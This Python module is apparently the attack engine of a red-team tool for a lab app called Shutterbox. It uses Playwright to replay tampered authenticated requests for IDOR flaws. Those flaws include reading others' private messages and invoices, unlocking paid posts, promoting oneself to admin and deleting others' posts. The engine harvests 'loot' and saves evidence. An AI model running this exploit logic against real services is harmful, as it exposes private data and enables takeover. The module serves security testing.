"""
Attack engine: replays a tampered, authenticated request for any Shutterbox IDOR
flaw, decides OPEN/CLOSED from the response, loots the exposed data, and grabs
browser evidence (screenshot + rendered DOM).

The probe itself goes through the browser's own session (page.request), so it
carries the real cookie and is exactly the request a pentester would replay. The
engine runs on a worker thread and streams (kind, payload) events to the GUI.

Writes (PATCH/DELETE flaws: IDOR-2/3/6) only fire when allow_writes is set.
"""
from __future__ import annotations

import json
import re
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Callable

from .flaws import FLAWS, Flaw

Emit = Callable[[str, object], None]


@dataclass
class NetItem:
    method: str
    url: str
    status: int
    is_target: bool = False
    body: str = ""


@dataclass
class Result:
    flaw_id: str = ""
    flaw_name: str = ""
    verdict: str = "UNKNOWN"          # OPEN / CLOSED / UNKNOWN / SKIPPED / ERROR
    reason: str = ""
    attacker: str = ""
    attacker_id: int | None = None
    target_id: int = 0
    method: str = "GET"
    api_url: str = ""
    http_status: int | None = None
    participants: list[str] = field(default_factory=list)
    messages: list[dict] = field(default_factory=list)
    loot: list[str] = field(default_factory=list)
    thread_dom: str = ""
    badge_text: str = ""
    screenshot: str = ""
    network: list[dict] = field(default_factory=list)
    raw_response: str = ""
    cvss_vector: str = ""
    started: str = ""
    finished: str = ""

    def to_json(self) -> str:
        return json.dumps(asdict(self), indent=2)


def _dig(data, dotted: str):
    cur = data
    for part in dotted.split("."):
        if isinstance(cur, dict) and part in cur:
            cur = cur[part]
        else:
            return None
    return cur


class AttackEngine:
    def __init__(self, emit: Emit, evidence_dir: Path):
        self.emit = emit
        self.evidence_dir = evidence_dir
        self._stop = False

    def stop(self):
        self._stop = True

    def log(self, msg: str, level: str = "info"):
        self.emit("log", {"level": level, "text": msg})

    # ---- verdict -----------------------------------------------------------
    def _decide(self, flaw: Flaw, status: int | None, data,
                attacker_id, attacker_name) -> tuple[str, str]:
        if status in (401, 403):
            return "CLOSED", (f"HTTP {status} — access check enforced "
                              "(secure mode or flaw patched).")
        if status == 404:
            return "CLOSED", "HTTP 404 — target not found / not exposed."
        if status is None:
            return "UNKNOWN", "No response captured."

        ok = status in (200, 201, 204)
        if not ok:
            return "UNKNOWN", f"HTTP {status} — inspect the response."

        p = flaw.proof
        if p == "dm_nonmember":
            msgs = (data or {}).get("messages") if isinstance(data, dict) else None
            parts = [x.get("username", "?") for x in (data or {}).get("participants", [])] \
                if isinstance(data, dict) else []
            if msgs and attacker_name and attacker_name.lower() not in [q.lower() for q in parts]:
                return "OPEN", (f"HTTP 200 returned {len(msgs)} private message(s) from a "
                                f"thread whose participants ({', '.join(parts) or '?'}) do "
                                f"NOT include '{attacker_name}'. Horizontal IDOR confirmed.")
            if msgs:
                return "UNKNOWN", "HTTP 200 but attacker is a participant — not proof."
        elif p == "post_unlocked":
            if isinstance(data, dict) and data.get("locked") is False \
                    and data.get("visibility") in ("subscribers", "followers"):
                return "OPEN", (f"HTTP 200 returned an unlocked '{data.get('visibility')}' "
                                f"post (caption + image) that the attacker has not paid for.")
            if isinstance(data, dict) and data.get("visibility") == "public":
                return "UNKNOWN", "Target is a public post — pick a subscribers/followers post."
        elif p == "invoice_foreign":
            owner = _dig(data, "subscription.subscriberId")
            if isinstance(data, dict) and owner is not None and owner != attacker_id:
                sub = _dig(data, "subscription.subscriber.username")
                return "OPEN", (f"HTTP 200 returned invoice #{data.get('id')} belonging to "
                                f"'{sub}' (not '{attacker_name}') — billing name, address "
                                "and card last4 exposed.")
            if isinstance(data, dict) and owner == attacker_id:
                return "UNKNOWN", "HTTP 200 but this invoice is the attacker's own."
        elif p == "profile_marker":
            if isinstance(data, dict) and self._marker and data.get("bio") == self._marker:
                return "OPEN", (f"HTTP 200 — the bio of '{data.get('username')}' (id "
                                f"{data.get('id')}) was overwritten by the attacker.")
        elif p == "role_admin":
            if isinstance(data, dict) and data.get("role") == "admin":
                return "OPEN", (f"HTTP 200 — '{data.get('username')}' is now role=admin. "
                                "Privilege escalation confirmed.")
        elif p == "deleted":
            return "OPEN", (f"HTTP {status} — the post was deleted by a user who doesn't "
                            "own it. Destructive IDOR confirmed.")
        return "UNKNOWN", f"HTTP {status} — inspect the response body."

    # ---- loot --------------------------------------------------------------
    def _collect_loot(self, flaw: Flaw, data, raw_text: str) -> list[str]:
        found: list[str] = []
        for fld in flaw.loot_fields:
            val = _dig(data, fld) if isinstance(data, dict) else None
            if val not in (None, "", []):
                found.append(f"{fld} = {val}")
        # DM bodies get the pattern treatment (door codes, tickets, promo codes)
        bodies = ""
        if isinstance(data, dict) and isinstance(data.get("messages"), list):
            bodies = "\n".join(m.get("body", "") for m in data["messages"])
        for pat in flaw.loot_patterns:
            for m in re.finditer(pat, bodies or raw_text, re.IGNORECASE):
                hit = m.group(0).strip()
                if hit and hit not in found:
                    found.append(hit)
        return found

    # ---- main --------------------------------------------------------------
    def run(self, base_url: str, flaw_id: str, target_id: int, attacker: str,
            headless: bool, slow_mo: int, allow_writes: bool = False) -> Result:
        from playwright.sync_api import sync_playwright

        flaw = FLAWS[flaw_id]
        base = base_url.rstrip("/")
        self._marker = f"[redteam {flaw.id} proof {datetime.now():%H%M%S}]"
        res = Result(flaw_id=flaw.id, flaw_name=flaw.name, method=flaw.method,
                     target_id=target_id, attacker=attacker,
                     cvss_vector=flaw.cvss_vector,
                     started=datetime.now().isoformat(timespec="seconds"))

        self.log(f"=== {flaw.id} · {flaw.name} ===", "hdr")
        if flaw.note:
            self.log(flaw.note, "muted")

        import os
        launch_kw: dict = {"headless": headless, "slow_mo": slow_mo}
        if os.environ.get("SBRT_CHROMIUM_PATH"):
            launch_kw["executable_path"] = os.environ["SBRT_CHROMIUM_PATH"]
        if os.environ.get("SBRT_NO_SANDBOX"):
            launch_kw["args"] = ["--no-sandbox"]
        if os.environ.get("SBRT_PROXY"):
            launch_kw["proxy"] = {"server": os.environ["SBRT_PROXY"]}

        self.log(f"Launching Chromium (headless={headless})…")
        with sync_playwright() as p:
            browser = p.chromium.launch(**launch_kw)
            context = browser.new_context()
            page = context.new_page()

            def on_response(resp):
                try:
                    if "/api/" not in resp.url:
                        return
                    res.network.append(asdict(NetItem(
                        resp.request.method, resp.url, resp.status, False, "")))
                    self.emit("network", {"method": resp.request.method,
                                          "url": resp.url, "status": resp.status,
                                          "is_target": False, "body": ""})
                except Exception:
                    pass
            page.on("response", on_response)

            try:
                self.log(f"Opening {base} …")
                page.goto(base, wait_until="domcontentloaded", timeout=30000)

                if attacker and attacker != "eve":
                    self.log(f"Switching lab user -> {attacker}")
                    page.request.post(base + "/api/auth/switch",
                                      data=json.dumps({"username": attacker}),
                                      headers={"content-type": "application/json"})
                    page.reload(wait_until="domcontentloaded")

                # who am I
                try:
                    mr = page.request.get(base + "/api/auth/me")
                    if mr.ok:
                        me = mr.json()
                        res.attacker = me.get("username", attacker)
                        res.attacker_id = me.get("id")
                        self.log(f"Acting as: {res.attacker} (id={res.attacker_id})", "good")
                    else:
                        self.log(f"/api/auth/me -> HTTP {mr.status}. "
                                 "Target may have no database.", "warn")
                except Exception as e:
                    self.log(f"Could not read /api/auth/me: {e}", "warn")

                # IDOR-6: promote YOURSELF
                if flaw.id == "IDOR-6" and res.attacker_id:
                    target_id = res.attacker_id
                    res.target_id = target_id

                api_url = base + flaw.api_path.format(id=target_id)
                res.api_url = api_url

                if flaw.write and not allow_writes:
                    self.log(f"{flaw.method} {flaw.api_path.format(id=target_id)} is a "
                             "write/destructive action — SKIPPED (enable the safety "
                             "switch to run it).", "warn")
                    self._screenshot(page, base, flaw, target_id, None)
                    return self._finish(res, "SKIPPED",
                                        "Write/destructive flaw not run (safety switch off).")

                # ---- replay the tampered request --------------------------
                body = None
                if flaw.body:
                    body = {k: (self._marker if v == "$MARKER" else v)
                            for k, v in flaw.body.items()}
                self.log(f"Replaying: {flaw.method} {flaw.api_path.format(id=target_id)}"
                         + (f"  body={json.dumps(body)}" if body else ""), "attack")

                req = page.request
                kw = {}
                if body is not None:
                    kw = {"data": json.dumps(body),
                          "headers": {"content-type": "application/json"}}
                resp = {"GET": req.get, "PATCH": req.patch,
                        "DELETE": req.delete, "POST": req.post}[flaw.method](api_url, **kw)
                res.http_status = resp.status
                raw = ""
                try:
                    raw = resp.text()
                except Exception:
                    pass
                res.raw_response = raw[:20000]
                self.log(f"API responded: HTTP {resp.status}",
                         "good" if resp.status < 400 else "warn")

                # record the money request in the Network tab
                res.network.append(asdict(NetItem(flaw.method, api_url, resp.status, True, raw[:20000])))
                self.emit("network", {"method": flaw.method, "url": api_url,
                                      "status": resp.status, "is_target": True,
                                      "body": raw[:20000]})

                data = None
                try:
                    data = json.loads(raw)
                except Exception:
                    pass
                if isinstance(data, dict):
                    res.participants = [x.get("username", "?")
                                        for x in data.get("participants", [])]
                    res.messages = [{"from": m.get("sender", {}).get("username", "?"),
                                     "body": m.get("body", "")}
                                    for m in data.get("messages", [])]

                verdict, reason = self._decide(flaw, resp.status, data,
                                               res.attacker_id, res.attacker)
                res.loot = self._collect_loot(flaw, data, raw)

                # ---- browser evidence -------------------------------------
                self._screenshot(page, base, flaw, target_id, data)
                return self._finish(res, verdict, reason)

            except Exception as e:
                self.log(f"Attack error: {e}", "err")
                return self._finish(res, "ERROR", str(e))
            finally:
                try:
                    context.close(); browser.close()
                except Exception:
                    pass

    def _screenshot(self, page, base: str, flaw: Flaw, target_id: int, data):
        """Navigate the SPA to the affected object and capture screenshot + DOM."""
        try:
            if flaw.nav_from and isinstance(data, dict):
                v = _dig(data, flaw.nav_from)
                nav = base + flaw.nav_template.format(v=v)
            elif "{id}" in flaw.spa_path:
                nav = base + flaw.spa_path.format(id=target_id)
            else:
                nav = base + flaw.spa_path
            self.log(f"Capturing evidence page: {nav}")
            page.goto(nav, wait_until="domcontentloaded", timeout=20000)
            page.wait_for_timeout(1400)
        except Exception as e:
            self.log(f"Evidence nav failed: {e}", "warn")

        # badge (DM flaw) + generic main-content DOM
        try:
            badge = page.get_by_text("aren't in this conversation")
            if badge.count():
                # engine Result is captured by the caller; stash via attribute
                self._last_badge = badge.first.inner_text()
            else:
                self._last_badge = ""
        except Exception:
            self._last_badge = ""
        try:
            main = page.locator("main, [role=main], body").first
            self._last_dom = main.inner_html(timeout=3000)[:20000]
        except Exception:
            self._last_dom = ""

        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        shot = self.evidence_dir / f"{flaw.id}_{target_id}_{ts}.png"
        try:
            page.screenshot(path=str(shot), full_page=True)
            self._last_shot = str(shot)
            self.log(f"Screenshot saved: {shot}", "good")
        except Exception as e:
            self._last_shot = ""
            self.log(f"Screenshot failed: {e}", "warn")

    def _finish(self, res: Result, verdict: str, reason: str) -> Result:
        res.verdict = verdict
        res.reason = reason
        res.badge_text = getattr(self, "_last_badge", "")
        res.thread_dom = getattr(self, "_last_dom", "")
        res.screenshot = getattr(self, "_last_shot", "")
        res.finished = datetime.now().isoformat(timespec="seconds")
        for a in ("_last_badge", "_last_dom", "_last_shot"):
            if hasattr(self, a):
                delattr(self, a)
        try:
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            rp = self.evidence_dir / f"report_{res.flaw_id}_{res.target_id}_{ts}.json"
            rp.write_text(res.to_json())
            self.log(f"Report saved: {rp}", "good")
        except Exception:
            pass
        self.emit("verdict", asdict(res))
        self.emit("done", asdict(res))
        return res
